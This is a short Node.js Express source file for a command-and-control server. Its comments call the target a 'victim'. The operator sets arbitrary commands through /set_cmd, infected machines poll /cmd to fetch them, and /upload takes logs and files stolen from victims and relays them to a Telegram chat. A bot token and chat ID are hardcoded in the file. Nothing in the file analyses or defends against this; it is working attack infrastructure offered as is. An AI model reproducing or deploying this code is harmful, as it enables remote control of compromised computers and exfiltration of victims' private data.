const express = require('express');
const multer = require('multer');
const axios = require('axios');
const app = express();
const upload = multer({ dest: '/tmp/' });

// --- CONFIGURATION ---
const BOT_TOKEN = "7294727334:AAFborxF-eqIY_FCQFApIR5aMqTQYe6glfE";
const CHAT_ID = "5797981463";
// This is where you store the command for the victim
let currentCommand = "WAIT"; 
// ---------------------

app.use(express.urlencoded({ extended: true }));
app.use(express.json());

// 1. Endpoint for you to SET the command (Example: /set_cmd?c=print('hi'))
app.get('/set_cmd', (req, res) => {
    const newCmd = req.query.c;
    if (newCmd) {
        currentCommand = newCmd;
        res.send("Command Updated to: " + currentCommand);
    } else {
        res.send("No command provided.");
    }
});

// 2. Endpoint for the victim to READ the command
app.get('/cmd', (req, res) => {
    res.send(currentCommand);
});

// 3. Endpoint for the victim to UPLOAD data/files
app.post('/upload', upload.single('document'), async (req, res) => {
    try {
        const logData = req.body.log;
        
        // If it's just text log
        if (logData) {
            await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
                chat_id: CHAT_ID,
                text: "📩 New Log: \n" + logData
            });
        }
        
        // If the victim sent a file/photo
        if (req.file) {
            const formData = new (require('form-data'))();
            const fs = require('fs');
            formData.append('chat_id', CHAT_ID);
            formData.append('document', fs.createReadStream(req.file.path));
            
            await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, formData, {
                headers: formData.getHeaders()
            });
        }

        res.status(200).send("OK");
    } catch (error) {
        res.status(500).send("Error");
    }
});

app.listen(3000, () => console.log('Server running on port 3000'));

